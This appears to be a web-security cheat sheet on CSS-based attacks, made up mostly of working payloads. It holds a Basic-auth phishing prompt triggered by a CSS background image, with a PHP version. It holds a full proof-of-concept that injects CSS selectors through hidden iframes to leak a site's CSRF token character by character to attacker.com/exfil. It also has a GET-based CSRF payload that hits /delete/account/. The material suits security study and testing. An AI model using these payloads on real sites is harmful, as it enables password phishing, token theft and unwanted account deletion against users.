## 401 phishing attack

```html
<html>
  <body>
     <x style="background-image: url(https://httpbin.org/basic-auth/user/passwd)"></x>
  </body>
</html>
```

The code shows a basic auth login prompt, this could be used to trick the user into to disclosing their password.

You can do this on your own website by returning a 401 response and the `WWW-Authenticate` header. Here is an example written in PHP:

```php
<?php
    header("HTTP/1.1 401 Unauthorized");
    header("WWW-Authenticate: Basic realm='Please login'");
    exit;
?>
```

Live demo (only works in Safari and IE(11 or less)):

https://jsfiddle.net/w493nnp9/18/

## Data Exfiltration

```html
<html>
    <style>
        #current {
            font-size: 32px;
            color: red;
        }
        #time_to_next {
            font-size: 24px;
            color: black;
        }
        #frames {
            visibility: hidden;
        }
    </style>
    <body>
        <div id="current"></div>
        <div id="time_to_next"></div>
        <div id="frames"></div>
    </body>
    <script>
        chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789".split("");
        known = "";
        target_time = new Date();
        timer = 0;
        function test_char(known, chars) {
            // Remove all the frames
            document.getElementById("frames").innerHTML = "";
            // Append the chars with the known chars
            css = build_css(chars.map(v => known + v));
            // Create an iframe to try the attack. If `X-Frame-Options` is blocking this you could use a new tab...
            frame = document.createElement("iframe");
            frame.src = "https://target.com/vuln_endpoint?vuln_attr=" + css;
            frame.style="visibility: hidden;"; //gotta be sneaky sneaky like
            document.getElementById("frames").appendChild(frame);
            // timer stuff because we want to be l33t
            clearInterval(timer);
            target_time = new Date();
            target_time.setSeconds(target_time.getSeconds() + 3);
            timer = setInterval(function() {
                var current_time = new Date();
                diff = target_time - current_time;
                document.getElementById("time_to_next").innerHTML = "Time to next reload: " + diff / 1000;
            }, 50);
            // in 3 seconds, after the iframe loads, check to see if we got a response yet
            setTimeout(function() {
                var oReq = new XMLHttpRequest();
                oReq.addEventListener("load", known_listener);
                oReq.open("GET", "http://attacker.com/currently_known_token");
                oReq.send();
            }, 3000);
        }
        function build_css(values) {
            css_payload = "";
            for(var value in values) {
                css_payload += "input[name=csrf][value^="
                    + values[value]
                    + "]~*{background-image:url(https://attacker.com/exfil/"
                    + values[value]
                    + ")%3B}"; //can't use an actual semicolon because that has a meaning in a url
            }
            return css_payload;
        }
        function known_listener () {
            document.getElementById("current").innerHTML = "Current Token: " + this.responseText;
            if(known != this.responseText) {
                known = this.responseText;
                test_char(known, chars);
            } else {
                known = this.responseText;
                alert("CSRF token is: " + known);
            }
        }
        test_char("", chars);
    </script>
</html>
```

Credits to [@d0nut](https://medium.com/@d0nut/exfiltration-via-css-injection-4e999f63097d) for this PoC.

This proof of concept guesses the CSRF token by abusing CSS selectors, it is possible to give an input element with a specific value different styling.

```html
<html>
   <head>
    <style>
      /* makes the text red if the value is "a" etc. */
      input[value=a] {
         color: red;
      }

      input[value=ab] {
         color: blue;
      }

      input[value=abc] {
         color: green;
      }
    </style>
   </head>
   <body>
      <input value="a">
      <input value="ab">
      <input value="abc">
   </body>
</html>
```

## GET-based CSRF

```html
<html>
   <body>
      <x style="background-image: url(/delete/account/)">
   </body>
</html>
```

GET-based CSRF is possible if the CSRF token is stored inside a cookie because images send cookies with the request.

## XSS in Internet Explorer
Read up all about it in here: https://blog.innerht.ml/cascading-style-scripting/ but in summary, you can achieve XSS in IE <= 10 quite easily and with a bit of luck also in IE 11.